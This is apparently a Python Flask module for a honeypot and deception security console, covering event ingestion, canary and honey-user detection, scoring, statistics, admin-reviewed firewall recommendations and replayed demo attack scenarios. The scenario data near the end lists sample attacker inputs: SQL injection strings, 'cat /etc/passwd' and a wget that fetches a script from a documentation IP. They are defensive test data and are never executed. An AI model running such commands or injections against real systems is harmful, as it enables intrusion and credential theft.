"""Core dashboard views, event ingestion, stats, metrics, and safe demo scenarios."""
from __future__ import annotations

import json
import logging
import time
from datetime import datetime, timedelta, timezone
from typing import Any

from flask import Blueprint, current_app, jsonify, render_template, request, session

from . import db, detection, intel, integrations, metrics, profiling, response, socketio
from .auth import actor, require, verify_ingest_key
from .util import now

logger = logging.getLogger(__name__)

bp = Blueprint("bp", __name__)


def _apply_identity_hooks(event: dict[str, Any]) -> dict[str, Any]:
    """Recognise honey-user logins and canary API keys prior to risk scoring."""
    details = event["details"]
    if event["event_type"] == "login_attempt":
        username = details.get("username", "").strip().lower()
        if username and db.q("SELECT 1 FROM honey_users WHERE username=?", (username,)):
            event["event_type"] = "honeyuser_auth"
            event["asset"] = "Honey account"

    raw_key = details.pop("api_key", None)
    if raw_key:
        token = raw_key.replace("dxk_live_", "")[:40]
        if db.q("SELECT 1 FROM canary_tokens WHERE token=? AND kind='apikey'", (token,)):
            event["event_type"] = "canary_access"
            event["canary_id"] = token
            event["asset"] = "Canary API key"
            details["api_key"] = f"dxk_live_{token[:4]}..."
        else:
            details["api_key"] = "unrecognised"
    return event


def process(raw: dict[str, Any]) -> dict[str, Any]:
    """Normalise, score, store, broadcast, enrich, and dispatch an incoming event."""
    app = current_app._get_current_object()
    event = _apply_identity_hooks(detection.normalize(raw))
    window_min = int(app.config["REPEAT_WINDOW_MIN"])
    cutoff = (
        datetime.now(timezone.utc) - timedelta(minutes=window_min)
    ).isoformat(timespec="milliseconds")
    recent_rows = db.q(
        "SELECT COUNT(*) AS n FROM events WHERE source=? AND ts>=?",
        (event["source"], cutoff),
    )
    recent = int(recent_rows[0]["n"])
    known_intel = intel.cached(event["source"])
    classification = detection.classify(event, recent, known_intel)
    timestamp = now()

    event_id = db.x(
        "INSERT INTO events(ts, source, asset, event_type, severity, score, reason, "
        "factors, details, canary_id) VALUES(?, ?, ?, ?, ?, ?, ?, ?, ?, ?)",
        (
            timestamp,
            event["source"],
            event["asset"],
            event["event_type"],
            classification["severity"],
            classification["score"],
            classification["reason"],
            json.dumps(classification["factors"]),
            json.dumps(event["details"]),
            event["canary_id"],
        ),
    )
    db.audit(
        f"event:{event_id}",
        "classified",
        f"{classification['severity']} ({classification['score']})",
    )
    rec_id = response.maybe_recommend(event["source"], event_id, classification["score"])

    result = {
        "id": event_id,
        "ts": timestamp,
        "source": event["source"],
        "asset": event["asset"],
        "event_type": event["event_type"],
        "canary_id": event["canary_id"],
        **classification,
        "details": event["details"],
    }
    socketio.emit("new_event", result)
    if rec_id:
        socketio.emit("new_recommendation", {"id": rec_id})
    if known_intel is None:
        intel.enrich_async(app, event["source"])
    integrations.dispatch(app, result, rec_id)
    return result


def _decode_event(row: dict[str, Any]) -> dict[str, Any]:
    row["factors"] = json.loads(row["factors"])
    row["details"] = json.loads(row["details"])
    return row


@socketio.on("connect")
def _socket_connect() -> bool | None:
    """Reject unauthenticated Socket.IO clients."""
    if not session.get("user"):
        return False
    return None


@bp.get("/")
@require("analyst", page=True)
def dashboard() -> Any:
    """Render the main SOC console."""
    return render_template("dashboard.html")


@bp.get("/login")
def login_page() -> Any:
    """Render the sign-in page."""
    return render_template("login.html")


@bp.post("/api/ingest")
def ingest() -> Any:
    """Accept decoy telemetry authenticated with X-Ingest-Key."""
    if not verify_ingest_key():
        return jsonify({"error": "unauthorized"}), 401
    try:
        payload = request.get_json(silent=True) or {}
        return jsonify(process(payload)), 201
    except ValueError as exc:
        return jsonify({"error": str(exc)}), 400


@bp.get("/api/events")
@require("analyst")
def events() -> Any:
    """List recent deception events up to a bounded limit."""
    raw_limit = request.args.get("limit", "100")
    try:
        limit = int(raw_limit)
    except ValueError:
        return jsonify({"error": "limit must be an integer"}), 400
    limit = max(1, min(limit, 500))
    rows = db.q("SELECT * FROM events ORDER BY id DESC LIMIT ?", (limit,))
    return jsonify([_decode_event(row) for row in rows])


@bp.get("/api/events/<int:eid>")
@require("analyst")
def event_detail(eid: int) -> Any:
    """Return full event breakdown, audit history, attacker profile, and cached intel."""
    rows = db.q("SELECT * FROM events WHERE id=?", (eid,))
    if not rows:
        return jsonify({"error": "not found"}), 404
    ev = _decode_event(rows[0])
    ev["history"] = db.q(
        "SELECT ts, action, note, actor FROM audit WHERE ref=? ORDER BY id",
        (f"event:{eid}",),
    )
    session_rows = [
        _decode_event(row)
        for row in db.q("SELECT * FROM events WHERE source=? ORDER BY id", (ev["source"],))
    ]
    ev["profile"] = profiling.profile(session_rows)
    ev["intel"] = intel.cached(ev["source"])
    return jsonify(ev)


@bp.get("/api/sessions/<source>")
@require("analyst")
def session_events(source: str) -> Any:
    """Return chronological events for a given attacker source."""
    rows = db.q("SELECT * FROM events WHERE source=? ORDER BY id", (source[:64],))
    return jsonify([_decode_event(row) for row in rows])


@bp.get("/api/stats")
@require("analyst")
def stats() -> Any:
    """Return aggregate KPI counts, severity breakdown, top sources, and timeline."""
    severity_counts = {"Low": 0, "Medium": 0, "High": 0, "Critical": 0}
    for row in db.q("SELECT severity, COUNT(*) AS n FROM events GROUP BY severity"):
        severity_counts[row["severity"]] = row["n"]

    event_types = {
        row["event_type"]: row["n"]
        for row in db.q("SELECT event_type, COUNT(*) AS n FROM events GROUP BY event_type")
    }
    top_sources = db.q(
        "SELECT source, COUNT(*) AS n, MAX(score) AS max_score "
        "FROM events GROUP BY source ORDER BY max_score DESC, n DESC LIMIT 5"
    )
    canary_hits = db.q(
        "SELECT COUNT(*) AS n FROM events WHERE event_type IN ('canary_access', 'honeyuser_auth')"
    )[0]["n"]
    timeline = db.q(
        "SELECT substr(ts, 12, 5) AS minute, COUNT(*) AS n "
        "FROM events GROUP BY substr(ts, 1, 16) ORDER BY substr(ts, 1, 16) DESC LIMIT 20"
    )[::-1]

    return jsonify(
        {
            "total": db.q("SELECT COUNT(*) AS n FROM events")[0]["n"],
            "severity": severity_counts,
            "types": event_types,
            "top_sources": top_sources,
            "canary_hits": canary_hits,
            "timeline": timeline,
        }
    )


@bp.get("/api/metrics")
@require("analyst")
def metrics_view() -> Any:
    """Return all chart series needed by the dashboard in a single request."""
    return jsonify(metrics.summary())


@bp.get("/api/recommendations")
@require("analyst")
def recs() -> Any:
    """Return recent firewall block recommendations."""
    return jsonify(db.q("SELECT * FROM recommendations ORDER BY id DESC LIMIT 50"))


@bp.post("/api/recommendations/<int:rid>/review")
@require("admin")
def review(rid: int) -> Any:
    """Approve or reject a pending firewall recommendation."""
    from . import lifecycle

    decision = str((request.get_json(silent=True) or {}).get("decision", ""))
    try:
        status = response.review(rid, decision, actor())
    except ValueError as exc:
        return jsonify({"error": str(exc)}), 400
    except LookupError as exc:
        return jsonify({"error": str(exc)}), 404

    if status == "approved":
        lifecycle.on_block_approved(current_app.config, rid, actor())
    socketio.emit("new_recommendation", {"id": rid})
    return jsonify(
        {
            "id": rid,
            "status": status,
            "note": "No firewall was changed. Apply the rule yourself.",
        }
    )


SCENARIOS: dict[str, tuple[str, list[tuple[float, str, str, dict[str, str]]]]] = {
    "bot": (
        "203.0.113.77",
        [
            (0.0, "page_probe", "Fake Admin Portal", {"path": "/admin"}),
            *[
                (
                    0.4,
                    "login_attempt",
                    "Fake Admin Portal",
                    {"username": user, "password_length": "8"},
                )
                for user in ("admin", "root", "administrator", "test")
            ],
            (0.4, "db_query", "Fake Database", {"query": "' OR 1=1--"}),
            (0.4, "page_probe", "Fake Admin Portal", {"path": "/wp-login.php"}),
        ],
    ),
    "operator": (
        "198.51.100.23",
        [
            (0.0, "page_probe", "Fake Admin Portal", {"path": "/admin"}),
            (
                3.0,
                "login_attempt",
                "Fake Admin Portal",
                {"username": "svc-backup-admin", "password_length": "14"},
            ),
            (9.0, "terminal_command", "Simulated Terminal", {"command": "whoami"}),
            (2.5, "terminal_command", "Simulated Terminal", {"command": "uname -a"}),
            (14.0, "terminal_command", "Simulated Terminal", {"command": "cat /etc/passwd"}),
            (
                4.0,
                "db_query",
                "Fake Database",
                {"query": "SELECT * FROM users WHERE id=1 OR 1=1--"},
            ),
            (
                21.0,
                "terminal_command",
                "Simulated Terminal",
                {"command": "wget http://198.51.100.9/x.sh"},
            ),
            (6.0, "canary_access", "Bait File", {"file": "customer_export.csv"}),
        ],
    ),
}


@bp.post("/api/simulate")
@require("admin")
def simulate() -> Any:
    """Replay synthetic events from RFC 5737 documentation IPs without real traffic."""
    name = (request.get_json(silent=True) or {}).get("scenario", "bot")
    if name not in SCENARIOS:
        return jsonify({"error": "scenario must be bot or operator"}), 400
    source_ip, steps = SCENARIOS[name]
    app = current_app._get_current_object()
    if name == "operator":
        db.x(
            "INSERT OR IGNORE INTO honey_users(username, note, created_ts) VALUES(?, ?, ?)",
            ("svc-backup-admin", "demo honey user", now()),
        )

    def run_scenario() -> None:
        with app.app_context():
            try:
                for delay, event_type, asset, details in steps:
                    time.sleep(delay)
                    process(
                        {
                            "event_type": event_type,
                            "source": source_ip,
                            "asset": asset,
                            "details": details,
                            "canary_id": "CNY-DEMO-0001" if event_type == "canary_access" else None,
                        }
                    )
            except Exception:
                logger.exception("Simulation scenario %r failed", name)

    socketio.start_background_task(run_scenario)
    return jsonify({"status": "started", "scenario": name, "steps": len(steps)}), 202
